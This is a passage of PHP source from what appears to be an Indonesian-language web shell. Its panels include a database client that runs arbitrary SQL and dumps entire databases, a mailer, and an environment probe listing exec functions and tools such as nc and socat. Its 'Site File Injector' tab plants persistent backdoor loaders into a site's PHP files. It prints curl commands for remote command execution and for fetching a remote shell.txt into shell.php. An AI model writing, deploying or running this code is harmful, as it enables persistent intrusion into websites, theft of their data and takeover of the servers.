$dbcli_edit_val = isset($_GET['dbedit']) ? (string)$_GET['dbedit'] : '';
$dbcli_edit_row = null; $dbcli_edit_err = '';
if ($dbcli_tbl_ok && $dbcli_cols['ok'] && $dbcli_pk !== '' && $dbcli_edit_val !== '') {
    $er = wpsx_db_select($dbcli_conn, 'SELECT * FROM ' . dbcli_qident($dbcli_conn['driver'], $dbcli_tbl) . ' WHERE ' . dbcli_qident($dbcli_conn['driver'], $dbcli_pk) . '=' . dbcli_quote($dbcli_conn, $dbcli_edit_val) . ' LIMIT 1');
    if ($er['ok']) {
        if (!empty($er['rows'])) $dbcli_edit_row = $er['rows'][0];
        else $dbcli_edit_err = 'Baris dengan ' . $dbcli_pk . '=' . $dbcli_edit_val . ' tidak ditemukan.';
    } else { $dbcli_edit_err = $er['err']; }
}
$dbcli_q_sql = isset($_POST['dbcli_sql']) ? (string)$_POST['dbcli_sql'] : '';
$dbcli_q_rows = null; $dbcli_q_msg = ''; $dbcli_q_ok = true;
if ($dbcli_conn && $dbcli_conn['ok'] && $dbcli_act === 'query' && trim($dbcli_q_sql) !== '') {
    $first = strtoupper(preg_replace('/^(\s|--[^\n]*\n|\/\*.*?\*\/)+/s', '', $dbcli_q_sql));
    if (preg_match('/^(SELECT|SHOW|DESCRIBE|DESC|EXPLAIN|PRAGMA|WITH|VALUES|TABLE)\b/', $first)) {
        $qr = wpsx_db_select($dbcli_conn, $dbcli_q_sql);
        if ($qr['ok']) { $dbcli_q_rows = $qr['rows']; $dbcli_q_msg = 'OK (' . count($qr['rows']) . ' baris).'; $dbcli_q_ok = true; }
        else { $dbcli_q_msg = 'Query error: ' . $qr['err']; $dbcli_q_ok = false; }
    } else {
        $qe = wpsx_db_exec($dbcli_conn, $dbcli_q_sql);
        if ($qe[0]) { $dbcli_q_msg = 'Query OK.'; $dbcli_q_ok = true; } else { $dbcli_q_msg = 'Query error: ' . $qe[1]; $dbcli_q_ok = false; }
    }
}
$dbcli_base = '?tab=dbcli&path=' . urlencode($cwd_real);
$dbcli_tbl_link = $dbcli_base . '&dbtbl=';
?>
<div class="box">
    <div class="name">Generic DB Client</div>
    <div class="muted" style="margin-bottom:10px;font-size:11px;">Konek manual ke MySQL / PostgreSQL / SQLite tanpa tergantung <code>wp-config.php</code>. Browse tabel, query, dan dump SQL.</div>
    <?php if ($dbcli_msg !== ''): ?>
        <div class="msg" style="color:<?php echo $dbcli_ok ? '#7ee787' : '#ff9da7'; ?>;margin-bottom:10px;"><?php echo h($dbcli_msg); ?></div>
    <?php endif; ?>
    <?php if ($dbcli_conn && $dbcli_conn['ok']): ?>
        <div style="padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;margin-bottom:12px;display:flex;flex-wrap:wrap;gap:8px;align-items:center;">
            <span class="muted">Terhubung:</span>
            <b style="color:#7ee787;"><?php echo h($dbcli_conn['driver']); ?></b>
            <code style="font-size:11px;"><?php echo h($dbcli_cfg['driver'] === 'sqlite' ? $dbcli_cfg['path'] : (($dbcli_cfg['user'] !== '' ? $dbcli_cfg['user'] . '@' : '') . $dbcli_cfg['host'] . ((int)$dbcli_cfg['port'] > 0 ? ':' . (int)$dbcli_cfg['port'] : '') . '/' . $dbcli_cfg['dbname'])); ?></code>
            <form method="post" style="margin-left:auto;">
                <input type="hidden" name="dbcli_act" value="disconnect">
                <input type="submit" class="btn btn-red" value="Disconnect" style="padding:2px 8px;font-size:10px;">
            </form>
        </div>
        <?php if ($dbcli_tables['ok']): ?>
            <div style="display:flex;flex-wrap:wrap;gap:5px;margin-bottom:10px;max-height:160px;overflow:auto;padding:6px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
                <span class="muted" style="width:100%;font-size:10px;">Klik tabel untuk browse (<?php echo count($dbcli_tables['list']); ?>):</span>
                <?php foreach ($dbcli_tables['list'] as $tname): ?>
                    <a class="btn" style="padding:2px 6px;font-size:10px;<?php echo $tname === $dbcli_tbl ? 'background:#1f6feb;border-color:#388bfd;' : ''; ?>" href="<?php echo h($dbcli_tbl_link . urlencode($tname)); ?>"><?php echo h($tname); ?></a>
                <?php endforeach; ?>
                <form method="post" style="width:100%;margin-top:4px;">
                    <input type="hidden" name="action" value="dbcli_dump">
                    <input type="hidden" name="dbtbl" value="__ALL__">
                    <input type="submit" class="btn btn-green" value="Dump semua tabel (.sql)" style="padding:2px 8px;font-size:10px;">
                </form>
            </div>
        <?php else: ?>
            <div class="muted" style="color:#ff9da7;margin-bottom:10px;">Gagal list tabel: <?php echo h($dbcli_tables['err']); ?></div>
        <?php endif; ?>
        <?php if ($dbcli_tbl !== '' && $dbcli_berr !== ''): ?>
            <div class="muted" style="color:#ff9da7;margin-bottom:8px;">Gagal browse <code><?php echo h($dbcli_tbl); ?></code>: <?php echo h($dbcli_berr); ?></div>
        <?php endif; ?>
        <?php if ($dbcli_tbl !== '' && $dbcli_rows !== null): ?>
            <div style="margin-bottom:14px;">
                <div class="muted" style="margin-bottom:6px;font-size:11px;display:flex;flex-wrap:wrap;gap:8px;align-items:center;">
                    <span>Tabel <code><?php echo h($dbcli_tbl); ?></code> &middot; total <b style="color:#7ee787;"><?php echo $dbcli_total; ?></b> baris &middot; halaman <?php echo $dbcli_page; ?> (100/hal)<?php if ($dbcli_cols['ok'] && $dbcli_pk === ''): ?> &middot; <span style="color:#e3b341;">tanpa PK tunggal: edit/hapus baris nonaktif</span><?php endif; ?></span>
                    <form method="post" style="display:inline;">
                        <input type="hidden" name="action" value="dbcli_dump">
                        <input type="hidden" name="dbtbl" value="<?php echo h($dbcli_tbl); ?>">
                        <input type="submit" class="btn btn-green" value="Dump .sql" style="padding:2px 8px;font-size:10px;">
                    </form>
                    <form method="post" style="display:inline;">
                        <input type="hidden" name="action" value="dbcli_csv">
                        <input type="hidden" name="dbtbl" value="<?php echo h($dbcli_tbl); ?>">
                        <input type="submit" class="btn btn-green" value="Export CSV" style="padding:2px 8px;font-size:10px;">
                    </form>
                </div>
                <?php if ($dbcli_cols['ok'] && $dbcli_pk !== '' && ($dbcli_edit_row !== null || $dbcli_edit_err !== '')): ?>
                <div style="margin-bottom:12px;padding:10px;background:#0f1117;border:1px solid #388bfd;border-radius:6px;">
                    <div class="muted" style="margin-bottom:8px;font-weight:bold;color:#e6edf3;">Edit baris &middot; <code><?php echo h($dbcli_tbl); ?></code> &middot; <?php echo h($dbcli_pk); ?>=<code><?php echo h($dbcli_edit_val); ?></code></div>
                    <?php if ($dbcli_edit_err !== ''): ?>
                        <div class="muted" style="color:#ff9da7;margin-bottom:8px;"><?php echo h($dbcli_edit_err); ?></div>
                    <?php else: ?>
                        <form method="post">
                            <input type="hidden" name="dbcli_act" value="row_save">
                            <input type="hidden" name="dbcli_tbl" value="<?php echo h($dbcli_tbl); ?>">
                            <input type="hidden" name="dbcli_page" value="<?php echo (int)$dbcli_page; ?>">
                            <input type="hidden" name="dbcli_pk_col" value="<?php echo h($dbcli_pk); ?>">
                            <input type="hidden" name="dbcli_pk_val" value="<?php echo h($dbcli_edit_val); ?>">
                            <div style="overflow:auto;">
                            <table>
                                <thead><tr><th>Kolom</th><th>Tipe</th><th>NULL</th><th>Value</th></tr></thead>
                                <tbody>
                                <?php foreach ($dbcli_cols['cols'] as $c): $cn = $c['name']; $cur = array_key_exists($cn, $dbcli_edit_row) ? $dbcli_edit_row[$cn] : null; $isNull = ($cur === null); $isPk = ($cn === $dbcli_pk); ?>
                                    <tr>
                                        <td><code><?php echo h($cn); ?></code><?php if ($isPk): ?> <span style="color:#e3b341;font-size:10px;">PRI</span><?php endif; ?><?php if (!empty($c['auto'])): ?> <span class="muted" style="font-size:10px;">auto</span><?php endif; ?></td>
                                        <td class="muted" style="font-size:10px;white-space:nowrap;"><?php echo h((string)$c['type']); ?></td>
                                        <td style="text-align:center;"><input type="checkbox" name="nul[<?php echo h($cn); ?>]" value="1"<?php echo $isNull ? ' checked' : ''; ?><?php echo $isPk ? ' disabled' : ''; ?>></td>
                                        <td>
                                            <?php if ($isPk): ?>
                                                <input type="text" value="<?php echo h($isNull ? '' : (string)$cur); ?>" disabled style="width:100%;box-sizing:border-box;font-size:11px;opacity:.7;">
                                            <?php elseif (dbcli_is_textarea($c['type'])): ?>
                                                <textarea name="f[<?php echo h($cn); ?>]" rows="3" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;"><?php echo h($isNull ? '' : (string)$cur); ?></textarea>
                                            <?php else: ?>
                                                <input type="text" name="f[<?php echo h($cn); ?>]" value="<?php echo h($isNull ? '' : (string)$cur); ?>" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                                            <?php endif; ?>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                                </tbody>
                            </table>
                            </div>
                            <div style="margin-top:8px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;">
                                <input type="submit" class="btn btn-green" value="Simpan Perubahan" onclick="return confirm('Update baris ini di <?php echo h(addslashes($dbcli_tbl)); ?>?');">
                                <a class="btn" href="<?php echo h($dbcli_tbl_link . urlencode($dbcli_tbl) . '&dbpage=' . $dbcli_page); ?>">Batal</a>
                                <span class="muted" style="font-size:10px;">Centang NULL = kolom diisi NULL (abaikan value). Kolom PRI tidak diubah.</span>
                            </div>
                        </form>
                    <?php endif; ?>
                </div>
                <?php endif; ?>
                <?php if ($dbcli_cols['ok']): ?>
                <div style="overflow:auto;max-height:420px;">
                <table>
                    <thead><tr><th>Aksi</th><?php foreach ($dbcli_cols['cols'] as $c): ?><th><?php echo h($c['name']); ?></th><?php endforeach; ?></tr></thead>
                    <tbody>
                    <?php if (empty($dbcli_rows)): ?>
                        <tr><td colspan="<?php echo count($dbcli_cols['cols']) + 1; ?>" class="muted">Tabel kosong.</td></tr>
                    <?php else: ?>
                        <?php foreach ($dbcli_rows as $row): ?>
                        <tr>
                            <td class="quick" style="white-space:nowrap;">
                                <?php if ($dbcli_pk !== '' && array_key_exists($dbcli_pk, $row)): $pkv = (string)$row[$dbcli_pk]; ?>
                                    <a class="btn" style="padding:2px 6px;font-size:10px;" href="<?php echo h($dbcli_tbl_link . urlencode($dbcli_tbl) . '&dbpage=' . $dbcli_page . '&dbedit=' . urlencode($pkv)); ?>">Edit</a>
                                    <form method="post" style="display:inline;">
                                        <input type="hidden" name="dbcli_act" value="row_delete">
                                        <input type="hidden" name="dbcli_tbl" value="<?php echo h($dbcli_tbl); ?>">
                                        <input type="hidden" name="dbcli_page" value="<?php echo (int)$dbcli_page; ?>">
                                        <input type="hidden" name="dbcli_pk_col" value="<?php echo h($dbcli_pk); ?>">
                                        <input type="hidden" name="dbcli_pk_val" value="<?php echo h($pkv); ?>">
                                        <input type="submit" class="btn btn-red" style="padding:2px 6px;font-size:10px;" value="Hapus" onclick="return confirm('Hapus baris <?php echo h(addslashes($dbcli_pk)); ?>=<?php echo h(addslashes($pkv)); ?> dari <?php echo h(addslashes($dbcli_tbl)); ?>?');">
                                    </form>
                                <?php else: ?>
                                    <span class="muted">-</span>
                                <?php endif; ?>
                            </td>
                            <?php foreach ($dbcli_cols['cols'] as $c): $v = array_key_exists($c['name'], $row) ? $row[$c['name']] : null; ?>
                            <td style="font-family:Consolas,monospace;font-size:11px;word-break:break-all;max-width:420px;"><?php echo $v === null ? '<span class="muted">NULL</span>' : h((string)$v); ?></td>
                            <?php endforeach; ?>
                        </tr>
                        <?php endforeach; ?>
                    <?php endif; ?>
                    </tbody>
                </table>
                </div>
                <details style="margin-top:8px;padding:8px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
                    <summary style="cursor:pointer;color:#7ee787;font-size:11px;">+ Insert baris baru</summary>
                    <form method="post" style="margin-top:8px;">
                        <input type="hidden" name="dbcli_act" value="row_insert">
                        <input type="hidden" name="dbcli_tbl" value="<?php echo h($dbcli_tbl); ?>">
                        <input type="hidden" name="dbcli_page" value="<?php echo (int)$dbcli_page; ?>">
                        <div style="overflow:auto;">
                        <table>
                            <thead><tr><th>Kolom</th><th>Tipe</th><th>NULL</th><th>Value</th></tr></thead>
                            <tbody>
                            <?php foreach ($dbcli_cols['cols'] as $c): $cn = $c['name']; $isAuto = !empty($c['auto']); ?>
                                <tr>
                                    <td><code><?php echo h($cn); ?></code><?php if ($isAuto): ?> <span class="muted" style="font-size:10px;">auto</span><?php endif; ?></td>
                                    <td class="muted" style="font-size:10px;white-space:nowrap;"><?php echo h((string)$c['type']); ?></td>
                                    <td style="text-align:center;">
                                        <?php if ($isAuto): ?><span class="muted">-</span><?php else: ?><input type="checkbox" name="nul[<?php echo h($cn); ?>]" value="1"<?php echo (!empty($c['nullable']) && empty($c['pk'])) ? ' checked' : ''; ?>><?php endif; ?>
                                    </td>
                                    <td>
                                        <?php if ($isAuto): ?>
                                            <span class="muted" style="font-size:10px;">auto increment</span>
                                        <?php elseif (dbcli_is_textarea($c['type'])): ?>
                                            <textarea name="f[<?php echo h($cn); ?>]" rows="2" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;"></textarea>
                                        <?php else: ?>
                                            <input type="text" name="f[<?php echo h($cn); ?>]" value="" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                                        <?php endif; ?>
                                    </td>
                                </tr>
                            <?php endforeach; ?>
                            </tbody>
                        </table>
                        </div>
                        <div style="margin-top:8px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;">
                            <input type="submit" class="btn btn-green" value="Insert Baris" onclick="return confirm('Insert baris baru ke <?php echo h(addslashes($dbcli_tbl)); ?>?');">
                            <span class="muted" style="font-size:10px;">Centang NULL = kolom diisi NULL (abaikan value). Kolom auto dilewati.</span>
                        </div>
                    </form>
                </details>
                <?php else: ?>
                <?php echo wpsx_html_table($dbcli_rows, 100); ?>
                <?php endif; ?>
                <div style="margin-top:8px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;">
                    <?php if ($dbcli_page > 1): ?>
                        <a class="btn" href="<?php echo h($dbcli_tbl_link . urlencode($dbcli_tbl) . '&dbpage=' . ($dbcli_page - 1)); ?>">&larr; Prev</a>
                    <?php endif; ?>
                    <?php if (($dbcli_page * 100) < $dbcli_total): ?>
                        <a class="btn" href="<?php echo h($dbcli_tbl_link . urlencode($dbcli_tbl) . '&dbpage=' . ($dbcli_page + 1)); ?>">Next &rarr;</a>
                    <?php endif; ?>
                    <a class="btn" href="<?php echo h($dbcli_base); ?>">Tutup browse</a>
                </div>
            </div>
        <?php endif; ?>
        <form method="post" style="padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <div class="muted" style="margin-bottom:6px;font-size:11px;">SQL Runner<?php if ($dbcli_cfg['driver'] === 'pgsql'): ?> (pgsql; schema public)<?php elseif ($dbcli_cfg['driver'] === 'sqlite'): ?> (sqlite)<?php else: ?> (mysql)<?php endif; ?>:</div>
            <textarea name="dbcli_sql" rows="4" style="width:100%;box-sizing:border-box;background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:8px;border-radius:6px;font-family:Consolas,monospace;font-size:12px;" placeholder="<?php echo $dbcli_cfg['driver'] === 'mysql' ? 'SELECT * FROM users LIMIT 20;' : ($dbcli_cfg['driver'] === 'pgsql' ? 'SELECT * FROM public.users LIMIT 20;' : 'SELECT * FROM sqlite_master LIMIT 20;'); ?>"><?php echo h($dbcli_q_sql); ?></textarea>
            <div style="margin-top:8px;">
                <input type="hidden" name="dbcli_act" value="query">
                <input type="submit" class="btn btn-green" value="Run Query" onclick="return confirm('Jalankan query ini ke database?');">
            </div>
        </form>
        <?php if ($dbcli_q_msg !== ''): ?>
            <div class="msg" style="color:<?php echo $dbcli_q_ok ? '#7ee787' : '#ff9da7'; ?>;margin-top:8px;"><?php echo h($dbcli_q_msg); ?></div>
        <?php endif; ?>
        <?php if ($dbcli_q_rows !== null): ?>
            <div style="margin-top:10px;">
                <div class="muted" style="margin-bottom:6px;font-size:11px;">Hasil query (<?php echo count($dbcli_q_rows); ?> baris):</div>
                <?php echo wpsx_html_table($dbcli_q_rows, 200); ?>
            </div>
        <?php endif; ?>
    <?php else: ?>
        <?php if ($dbcli_cfg && $dbcli_conn && !$dbcli_conn['ok']): ?>
            <div class="msg" style="color:#ff9da7;margin-bottom:10px;">Koneksi tersimpan gagal dibuka ulang: <?php echo h($dbcli_conn['err']); ?></div>
        <?php endif; ?>
        <form method="post" style="padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <input type="hidden" name="dbcli_act" value="connect">
            <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:8px;">
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">Driver</div>
                    <select name="dbcli_driver" style="width:100%;font-size:11px;">
                        <?php foreach (array('mysql','pgsql','sqlite') as $dopt): ?><option value="<?php echo h($dopt); ?>"<?php echo in_array($dopt, $dbcli_avail, true) ? '' : ' disabled'; ?>><?php echo h($dopt); ?><?php echo in_array($dopt, $dbcli_avail, true) ? '' : ' (driver tidak tersedia)'; ?></option><?php endforeach; ?>
                    </select>
                </div>
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">Host</div>
                    <input type="text" name="dbcli_host" value="localhost" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">Port (kosong = default)</div>
                    <input type="text" name="dbcli_port" value="" placeholder="3306 / 5432" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">User</div>
                    <input type="text" name="dbcli_user" value="" autocomplete="off" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">Password</div>
                    <input type="password" name="dbcli_pass" value="" autocomplete="new-password" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
                <div>
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">Database</div>
                    <input type="text" name="dbcli_db" value="" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
                <div style="grid-column:1/-1;">
                    <div class="muted" style="margin-bottom:3px;font-size:10px;">SQLite file path (khusus driver sqlite)</div>
                    <input type="text" name="dbcli_path" value="" placeholder="/var/www/app/database.sqlite" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                </div>
            </div>
            <div style="margin-top:10px;">
                <input type="submit" class="btn btn-green" value="Connect">
                <span class="muted" style="font-size:10px;margin-left:6px;">Kredensial disimpan di session PHP (server-side), bukan di URL.</span>
            </div>
        </form>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'mail'): ?>
<form method="post" class="box mail-form">
    <div class="name">Kirim Email</div>
    <div class="mf-sub">Mailer <code>mail()</code> from: <code><?php echo h($m_from_addr); ?></code><?php if ($m_user !== ''): ?> <span class="muted">&middot; akun: <?php echo h($m_user); ?><?php echo $m_box_list ? ' &middot; mailbox: ' . h(implode(', ', array_slice($m_box_list, 0, 4))) : ''; ?></span><?php endif; ?></div>

    <div class="mf-row">
        <label class="mf-label" for="mf-to">Email Target</label>
        <input type="text" id="mf-to" name="m_to" value="<?php echo h(isset($_POST['m_to']) ? $_POST['m_to'] : ''); ?>" placeholder="contoh: admin@site.com atau a@x.com, b@y.com" autocomplete="off">
    </div>

    <div class="mf-cols">
        <div class="mf-col">
            <label class="mf-label" for="mf-from-name">Nama Pengirim</label>
            <input type="text" id="mf-from-name" name="m_from_name" value="<?php echo h(isset($_POST['m_from_name']) ? $_POST['m_from_name'] : ''); ?>" placeholder="contoh: Admin Website" autocomplete="off">
        </div>
        <div class="mf-col">
            <label class="mf-label" for="mf-subject">Subjek</label>
            <input type="text" id="mf-subject" name="m_subject" value="<?php echo h(isset($_POST['m_subject']) ? $_POST['m_subject'] : ''); ?>" placeholder="kosong = Notifikasi Akses Website" autocomplete="off">
        </div>
    </div>

    <div class="mf-row">
        <label class="mf-label" for="mf-body">Pesan</label>
        <textarea id="mf-body" name="m_body" rows="10" placeholder="kosong = notifikasi akses otomatis (waktu, IP, website)"><?php echo h(isset($_POST['m_body']) ? $_POST['m_body'] : ''); ?></textarea>
    </div>

    <div class="mf-foot">
        <input type="submit" name="mail_action" value="Kirim" class="btn btn-green">
    </div>
</form>
<?php endif; ?>
<?php if ($tab === 'inject'): ?>
<?php
$ij = rct_state_load($rct_inj_manifest);
$ij_key = isset($ij['key']) ? $ij['key'] : '';
$ij_map = isset($ij['files']) && is_array($ij['files']) ? $ij['files'] : array();
$ij_files = rct_inj_scan($rct_inj_root);
$ij_inj = 0; $ij_w = 0;
foreach ($ij_files as $ij_f) {
    if (@is_writable($ij_f)) $ij_w++;
    $ij_src = @file_get_contents($ij_f);
    if ($ij_src !== false && strpos($ij_src, '/*RCT-INJ:START*/') !== false) $ij_inj++;
}
$ij_show = array_slice($ij_files, 0, 400);
$ij_cnt = count($ij_files);
$ij_url = 'http://' . (isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : 'domain') . '/index.php';
?>
<div class="box">
    <div class="name">Site File Injector</div>
    <div class="muted" style="font-size:11px;margin:4px 0 12px 0;">
        nyisipin loader ber-marker ke ujung file PHP situs. shell utama hilang, loader tetap jalan di file aplikasi.
        docroot: <code><?php echo h($rct_inj_root); ?></code>
    </div>

    <div style="display:flex; gap:10px; flex-wrap:wrap; margin-bottom:14px;">
        <div class="mail-form" style="flex:1;min-width:150px;padding:10px;margin:0;background:#0f1117;">
            <div class="muted" style="font-size:10px;text-transform:uppercase;">file php</div>
            <div style="font-size:18px;color:#e6edf3;"><?php echo $ij_cnt; ?></div>
        </div>
        <div class="mail-form" style="flex:1;min-width:150px;padding:10px;margin:0;background:#0f1117;">
            <div class="muted" style="font-size:10px;text-transform:uppercase;">writable</div>
            <div style="font-size:18px;color:#7ee787;"><?php echo $ij_w; ?></div>
        </div>
        <div class="mail-form" style="flex:1;min-width:150px;padding:10px;margin:0;background:#0f1117;">
            <div class="muted" style="font-size:10px;text-transform:uppercase;">sudah ter-inject</div>
            <div style="font-size:18px;color:#e3b341;"><?php echo $ij_inj; ?></div>
        </div>
    </div>

    <?php if ($ij_key === ''): ?>
        <div class="msg" style="margin-bottom:12px;">Key belum dibuat — klik <b>Key baru</b> dulu sebelum inject.</div>
    <?php else: ?>
        <div class="mf-row">
            <label class="mf-label">Key akses</label>
            <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
                <input type="text" id="ij-key" value="<?php echo h($ij_key); ?>" readonly style="flex:1;min-width:200px;font-family:Consolas,monospace;">
                <button type="button" class="btn" onclick="rctCopy('ij-key')">Copy</button>
            </div>
        </div>
        <div class="mf-row">
            <label class="mf-label">Cara manggil</label>
            <pre class="mail-log" style="margin:0;">cek hidup : <?php echo h($ij_url); ?>?rct=<?php echo h($ij_key); ?>            &rarr; balik "RCT" doang
exec GET  : <?php echo h($ij_url); ?>?rct=<?php echo h($ij_key); ?>&c=<?php echo urlencode('echo 7*6;'); ?>

exec POST : curl -s --data-urlencode "c=echo 7*6;" "<?php echo h($ij_url); ?>?rct=<?php echo h($ij_key); ?>"
file      : curl -s --data-urlencode "f=/path/a.txt" --data-urlencode "d=isi" "<?php echo h($ij_url); ?>?rct=<?php echo h($ij_key); ?>"
fetch     : curl -s --data-urlencode "u=http://host/shell.txt" --data-urlencode "f=/path/shell.php" "<?php echo h($ij_url); ?>?rct=<?php echo h($ij_key); ?>"</pre>
        </div>
        <div class="mf-row">
            <label class="mf-label">Payload yang ditanam</label>
            <pre class="mail-log" style="margin:0;max-height:120px;"><?php echo h(rct_inj_payload($ij_key)); ?></pre>
        </div>
    <?php endif; ?>

    <div class="mf-foot" style="border-top:none;padding-top:0;">
        <form method="post" style="display:inline;"><input type="hidden" name="inject_act" value="newkey"><input type="submit" class="btn btn-yellow" value="Key baru"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="inject_act" value="revert"><input type="submit" class="btn btn-red" value="Revert semua" onclick="return confirm('Cabut marker dari semua file yang ter-inject?');"></form>
        <span class="muted" style="font-size:11px;">backup asli: <code>.rct_inj/</code> &middot; manifest: <code>.rct_inject.json</code></span>
    </div>
</div>

<form method="post" class="box">
    <div class="name" style="margin-bottom:8px;">File kandidat (<?php echo count($ij_show); ?><?php echo $ij_cnt > 400 ? ' dari ' . $ij_cnt : ''; ?>)</div>
    <div style="max-height:420px;overflow:auto;">
        <table class="fm-table">
            <tr><th class="col-check"><input type="checkbox" onclick="var c=document.querySelectorAll('input[name=\'inj[]\']');for(var i=0;i<c.length;i++)c[i].checked=this.checked;"></th><th>file</th><th class="col-small">size</th><th class="col-small">status</th></tr>
            <?php foreach ($ij_show as $ij_f):
                $ij_has = strpos((string)@file_get_contents($ij_f), '/*RCT-INJ:START*/') !== false;
                $ij_wr  = @is_writable($ij_f);
                $ij_st  = $ij_has ? array('ter-inject', '#e3b341') : ($ij_wr ? array('writable', '#7ee787') : array('read-only', '#8e99ab'));
                $ij_rel = ltrim(str_replace($rct_inj_root, '', $ij_f), '/');
            ?>
            <tr>
                <td class="col-check"><input type="checkbox" name="inj[]" value="<?php echo h($ij_f); ?>" <?php echo $ij_has ? 'checked disabled' : ($ij_wr ? '' : 'disabled'); ?>></td>
                <td class="col-name" style="font-size:11px;"><?php echo h($ij_rel); ?></td>
                <td class="col-small" style="font-size:11px;"><?php echo h(format_size(@filesize($ij_f))); ?></td>
                <td class="col-small" style="font-size:11px;color:<?php echo $ij_st[1]; ?>;"><?php echo $ij_st[0]; ?></td>
            </tr>
            <?php endforeach; ?>
            <?php if (!$ij_show) echo '<tr><td colspan="4">Nggak ada file .php di docroot.</td></tr>'; ?>
        </table>
    </div>
    <div class="mf-foot">
        <button type="submit" name="inject_act" value="inject" class="btn btn-green" onclick="return confirm('Tanam loader ke file terpilih? Backup .rct_inj dibuat dulu.');">Inject terpilih</button>
        <button type="submit" name="inject_act" value="revert" class="btn btn-red" onclick="return confirm('Cabut marker dari file terpilih?');">Revert terpilih</button>
    </div>
</form>
<?php endif; ?>
<?php if ($tab === 'info'): ?>
<?php
$i_uid   = function_exists('posix_geteuid') ? @posix_geteuid() : '-';
$i_gid   = function_exists('posix_getegid') ? @posix_getegid() : '-';
$i_os    = function_exists('php_uname') ? @php_uname('s') . ' ' . @php_uname('r') . ' ' . @php_uname('m') : '-';
$i_sapi  = function_exists('php_sapi_name') ? @php_sapi_name() : '-';
$i_tmp   = @sys_get_temp_dir();
$i_tmpw  = ($i_tmp !== '' && @is_writable($i_tmp));
$i_cwdw  = @is_writable($cwd_real);
$i_drw   = (!empty($_SERVER['DOCUMENT_ROOT']) && @is_writable($_SERVER['DOCUMENT_ROOT']));
$i_proc  = @is_readable('/proc/self/status');
$i_cg    = @file_get_contents('/proc/1/cgroup');
$i_ctn   = @file_exists('/.dockerenv') || ($i_cg && preg_match('/docker|lxc|kubepods/i', $i_cg));
$i_fns = array('exec','shell_exec','system','passthru','popen','proc_open','pcntl_exec','expect_popen','putenv','dl','mail','imap_open','mysqli_connect','fsockopen','symlink','link','chmod','copy','rename','tmpfile','glob');
$i_bins = array('bash','sh','dash','busybox','nc','ncat','socat','python','python3','perl','ruby','node','php','wget','curl','gcc','make','nasm','git','tar','zip','unzip','openssl','base64','crontab','systemctl','docker','mysql','psql','redis-cli','nmap','tcpdump','grep','find');
$i_exts = array('curl','openssl','mysqli','pdo_mysql','pdo_sqlite','sqlite3','zip','posix','pcntl','sockets','mbstring','iconv','gd','imagick','ftp','ssh2','ffi','com_dotnet','json','xml','simplexml','dom','phar','fileinfo');
$i_limits = array(
    'memory_limit' => @ini_get('memory_limit'),
    'max_execution_time' => @ini_get('max_execution_time'),
    'post_max_size' => @ini_get('post_max_size'),
    'upload_max_filesize' => @ini_get('upload_max_filesize'),
    'max_input_vars' => @ini_get('max_input_vars'),
    'max_file_uploads' => @ini_get('max_file_uploads'),
    'allow_url_fopen' => @ini_get('allow_url_fopen'),
    'allow_url_include' => @ini_get('allow_url_include'),
    'display_errors' => @ini_get('display_errors'),
    'session.save_path' => @ini_get('session.save_path'),
    'open_basedir' => $open_basedir !== '' ? $open_basedir : '(kosong)',
    'user_ini.filename' => @ini_get('user_ini.filename'),
);
?>
<div class="box">
    <div class="name">Runtime &amp; Environment</div>
    <table style="margin-top:10px;">
        <tr><td>PHP</td><td><b><?php echo h(PHP_VERSION); ?></b> (<?php echo h($i_sapi); ?>)</td><td>OS</td><td><?php echo h($i_os); ?></td></tr>
        <tr><td>User</td><td><?php echo h($self_user); ?> (uid <?php echo h($i_uid); ?>, gid <?php echo h($i_gid); ?>)</td><td>Host</td><td><?php echo h($hostname); ?></td></tr>
        <tr><td>Docroot</td><td style="word-break:break-all;"><?php echo h($doc_root); ?> <?php echo $i_drw ? '<span style="color:#7ee787;">[w]</span>' : '<span style="color:#ff7b72;">[ro]</span>'; ?></td><td>CWD</td><td style="word-break:break-all;"><?php echo h($cwd_real); ?> <?php echo $i_cwdw ? '<span style="color:#7ee787;">[w]</span>' : '<span style="color:#ff7b72;">[ro]</span>'; ?></td></tr>
        <tr><td>Temp</td><td style="word-break:break-all;"><?php echo h($i_tmp); ?> <?php echo $i_tmpw ? '<span style="color:#7ee787;">[w]</span>' : '<span style="color:#ff7b72;">[ro]</span>'; ?></td><td>/proc</td><td><?php echo $i_proc ? '<span style="color:#7ee787;">readable</span>' : '<span style="color:#ff7b72;">blocked</span>'; ?></td></tr>
